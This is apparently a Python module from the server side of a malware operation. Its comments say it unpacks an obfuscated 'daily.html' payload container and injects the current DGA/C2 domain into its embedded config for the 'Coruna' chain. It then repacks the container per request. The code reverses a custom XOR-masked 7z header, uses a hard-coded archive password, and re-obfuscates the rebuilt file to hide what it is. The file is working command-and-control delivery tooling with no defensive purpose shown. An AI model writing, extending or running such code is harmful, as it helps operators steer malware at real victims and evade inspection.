"""sync/daily.html 解包 → 注入 C2 域名 → 回编译（Coruna 链 config/list 依赖正确 Host）。"""
from __future__ import annotations

import json
import os
import shutil
import struct
import subprocess
import tempfile
import zlib
from functools import lru_cache
from typing import Optional, Tuple

from app.logger import logger

XOR_KEY = 0x1234567800ABCDEF
MAGIC_LO = 0xA000900010804
MAGIC_HI = 0x9812000B0F0D0C
SEVENZ_MAGIC = 0x4001C27AFBC7A37
PASSWORD = "c73dfcfd60a0c7ebcc03352d433349bc"

_SEVENZIP_PATHS = (
    os.environ.get("SEVENZIP", ""),
    "/usr/bin/7z",
    "/opt/homebrew/bin/7z",
    "7z",
)


def _find_7z() -> Optional[str]:
    for p in _SEVENZIP_PATHS:
        if not p:
            continue
        if os.path.sep in p and os.path.isfile(p):
            return p
        if os.path.sep not in p:
            return p
    return None


def _find_header_base(data: bytes) -> Optional[int]:
    for base in range(0, 8):
        if base + 32 > len(data):
            continue
        magic_lo = struct.unpack_from("<Q", data, base + 16)[0]
        magic_hi = struct.unpack_from("<Q", data, base + 24)[0]
        if magic_lo == MAGIC_LO and magic_hi == MAGIC_HI:
            return base
    return None


def _fix_header(data: bytes, base: int) -> bytes:
    buf = bytearray(data[base:])
    v9 = bytearray(buf[0:32])
    raw_offset = struct.unpack_from("<Q", v9, 0)[0]
    data_offset = raw_offset ^ XOR_KEY
    raw_length = struct.unpack_from("<Q", v9, 8)[0]
    data_length = raw_length ^ XOR_KEY
    payload_start = 32 + data_offset
    payload_end = payload_start + data_length
    if payload_end > len(buf):
        raise ValueError("daily.html payload bounds error")
    struct.pack_into("<Q", v9, 0, SEVENZ_MAGIC)
    struct.pack_into("<Q", v9, 12, data_offset)
    struct.pack_into("<Q", v9, 20, data_length)
    payload = bytes(buf[payload_start:payload_end])
    struct.pack_into("<I", v9, 28, zlib.crc32(payload) & 0xFFFFFFFF)
    header_crc_region = bytes(v9[12:32])
    struct.pack_into("<I", v9, 8, zlib.crc32(header_crc_region) & 0xFFFFFFFF)
    buf[0:32] = v9
    return bytes(buf)


def _obfuscate_header(sevenz_data: bytes) -> bytes:
    new_data_offset = struct.unpack_from("<Q", sevenz_data, 12)[0]
    new_data_length = struct.unpack_from("<Q", sevenz_data, 20)[0]
    enc_offset = new_data_offset ^ XOR_KEY
    enc_length = new_data_length ^ XOR_KEY
    obfuscated = bytearray(32)
    struct.pack_into("<Q", obfuscated, 0, enc_offset)
    struct.pack_into("<Q", obfuscated, 8, enc_length)
    struct.pack_into("<Q", obfuscated, 16, MAGIC_LO)
    struct.pack_into("<Q", obfuscated, 24, MAGIC_HI)
    return bytes(obfuscated) + sevenz_data[32:]


def _extract_inner(sync_data: bytes) -> bytes:
    sevenzip = _find_7z()
    if not sevenzip:
        raise RuntimeError("7z not found for daily.html unpack")
    base = _find_header_base(sync_data)
    if base is None:
        raise ValueError("daily.html: invalid sync payload header")
    sevenz_data = _fix_header(sync_data, base)
    tmpdir = tempfile.mkdtemp()
    try:
        sevenz_path = os.path.join(tmpdir, "payload.7z")
        with open(sevenz_path, "wb") as f:
            f.write(sevenz_data)
        result = subprocess.run(
            [sevenzip, "x", f"-p{PASSWORD}", f"-o{tmpdir}", sevenz_path, "-y"],
            capture_output=True,
            text=True,
        )
        if result.returncode != 0:
            raise RuntimeError(f"7z extract failed: {result.stderr.strip()}")
        inner_path = os.path.join(tmpdir, "tmp.dylib")
        if not os.path.isfile(inner_path):
            raise RuntimeError("daily.html: missing tmp.dylib in container")
        return open(inner_path, "rb").read()
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


def _pack_inner(config_raw: bytes) -> bytes:
    sevenzip = _find_7z()
    if not sevenzip:
        raise RuntimeError("7z not found for daily.html pack")
    tmpdir = tempfile.mkdtemp()
    try:
        dylib_path = os.path.join(tmpdir, "tmp.dylib")
        with open(dylib_path, "wb") as f:
            f.write(config_raw)
        new_7z_path = os.path.join(tmpdir, "new.7z")
        result = subprocess.run(
            [sevenzip, "a", "-mx=9", "-mhe=on", f"-p{PASSWORD}", new_7z_path, dylib_path],
            capture_output=True,
            text=True,
        )
        if result.returncode != 0:
            raise RuntimeError(f"7z pack failed: {result.stderr.strip()}")
        new_7z = open(new_7z_path, "rb").read()
        return _obfuscate_header(new_7z)
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


def inject_c2_origin(config: dict, c2_origin: str) -> dict:
    """将 config.json 内 http://[HOST_PLACEHOLDER] 换成当前 DGA/C2 源站。"""
    origin = c2_origin.rstrip("/")
    host_only = origin.split("://", 1)[-1] if "://" in origin else origin

    def walk(obj):
        if isinstance(obj, dict):
            return {k: walk(v) for k, v in obj.items()}
        if isinstance(obj, list):
            return [walk(v) for v in obj]
        if isinstance(obj, str):
            s = obj.replace("http://[HOST_PLACEHOLDER]", origin)
            s = s.replace("https://[HOST_PLACEHOLDER]", origin)
            if "[HOST_PLACEHOLDER]" in s:
                s = s.replace("[HOST_PLACEHOLDER]", host_only)
            return s
        return obj

    return walk(config)


@lru_cache(maxsize=64)
def _build_daily_cached(template_path: str, template_mtime: float, c2_origin: str) -> bytes:
    raw = open(template_path, "rb").read()
    inner = _extract_inner(raw)
    config = json.loads(inner.decode("utf-8"))
    config = inject_c2_origin(config, c2_origin)
    config_raw = json.dumps(config, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    return _pack_inner(config_raw)


def build_daily_html_for_request(template_path: str, c2_origin: str) -> Tuple[bytes, bool]:
    """按请求 Host 动态生成 daily.html。返回 (body, from_cache)。"""
    mtime = os.path.getmtime(template_path)
    try:
        body = _build_daily_cached(template_path, mtime, c2_origin)
        info = _build_daily_cached.cache_info()
        from_cache = info.hits > 0
        return body, from_cache
    except Exception as e:
        logger.error(f"daily.html dynamic pack failed: {e}")
        raise
